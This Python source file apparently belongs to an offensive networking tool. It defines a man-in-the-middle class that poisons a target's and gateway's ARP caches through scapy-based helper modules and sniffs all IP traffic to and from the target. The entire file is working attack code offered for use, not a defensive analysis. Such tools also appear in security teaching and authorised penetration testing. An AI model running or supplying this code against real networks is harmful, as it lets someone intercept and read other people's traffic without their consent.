from scapy.config import conf
from scapy.interfaces import NetworkInterface

from . import arpspoof
from . import packetsniff
from . import utils


# TODO: move ip forwarding into here??
class MITM:
    def __init__(
        self,
        target: str,
        gateway: str | None = None,
        iface: NetworkInterface | None = None,
    ):
        self.target = target
        self.iface = iface if iface is not None else conf.iface
        self.gateway = gateway

    def attack(self):
        gateway = self.gateway or utils.get_gateway_address(self.iface)
        spoofer = arpspoof.Spoofer(self.target, gateway, self.iface)
        # TODO: allow filter to be controlled by caller?
        sniffer = packetsniff.Sniffer(self.iface, bpf_filter=f"ip host {self.target}")
        print(
            f"starting attack... iface={self.iface.name}, target={self.target}, gateway={gateway}"
        )

        # TODO: extract for more flexibility (use MITM without blocking?)?
        try:
            print("-> poisoning ARP caches ...")
            spoofer.start()
            print("-> sniffing: press Ctrl-C to stop")
            sniffer.start()
            sniffer.join()
        except KeyboardInterrupt:
            print("\n-> cleaning up...")
        finally:
            sniffer.stop()
            spoofer.stop()
            # TODO: summary?
